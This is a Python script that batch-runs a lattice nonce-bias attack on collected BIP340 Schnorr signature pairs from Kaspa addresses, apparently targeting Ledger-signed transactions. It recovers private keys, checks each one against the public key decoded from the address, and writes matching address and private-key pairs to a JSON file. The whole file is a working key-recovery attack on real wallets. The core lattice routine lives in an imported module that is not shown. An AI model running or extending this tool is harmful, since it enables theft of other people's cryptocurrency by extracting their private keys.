"""Kaspa Ledger-bias recovery: run the BIP340 lattice on collected (e, s) pairs."""
import json
import sys
import time

import recover as R

CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
OUT = "kaspa_recovered.json"


def pub_from_addr(addr):
    pos = addr.rfind(":")
    if pos < 0:
        pos = addr.rfind("1")
    data = addr[pos + 1:]
    body = data[:-8]
    acc = 0
    bits = 0
    out = []
    for c in body:
        v = CHARSET.index(c)
        acc = (acc << 5) | v
        bits += 5
        while bits >= 8:
            bits -= 8
            out.append((acc >> bits) & 0xFF)
    return bytes(out)[-32:]


def main():
    recs = []
    with open("kaspa_pairs.jsonl", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    print("records", len(recs), flush=True)
    ok = []
    t0 = time.time()
    for i, d in enumerate(recs):
        pairs = d.get("pairs")
        if not pairs or len(pairs) < 50:
            continue
        pairs = [(int(p[0]), int(p[1])) for p in pairs]
        addr = d["addr"]
        print("=== %d %s pairs=%d" % (i, addr, len(pairs)), flush=True)
        m = min(64, len(pairs))
        attempts = 2 if len(pairs) >= 64 else 2
        res = None
        try:
            res = R.recover_with_windows(pairs, bits=6, lsb=True, samples=m,
                                         attempts=attempts, seed=113,
                                         bkz_block=30, bkz_loops=8)
        except Exception as e:
            print("  err", e, flush=True)
            continue
        if res is None:
            # wider search for hard ones
            try:
                res = R.recover_with_windows(pairs, bits=6, lsb=True, samples=m,
                                             attempts=8, seed=7,
                                             bkz_block=40, bkz_loops=8)
            except Exception as e:
                print("  err2", e, flush=True)
        if res is None:
            continue
        key, first_nonce, attempt = res
        x = R.point_mul(key, R.G)[0]
        pub = pub_from_addr(addr)
        match = (x == int.from_bytes(pub, "big"))
        print("KEY %s %064x match=%s attempt=%s" % (addr, key, match, attempt), flush=True)
        if match:
            ok.append({"addr": addr, "key": "%064x" % key})
            json.dump(ok, open(OUT, "w"), indent=1)
    print("DONE ok=%d elapsed=%ds" % (len(ok), time.time() - t0), flush=True)


if __name__ == "__main__":
    main()
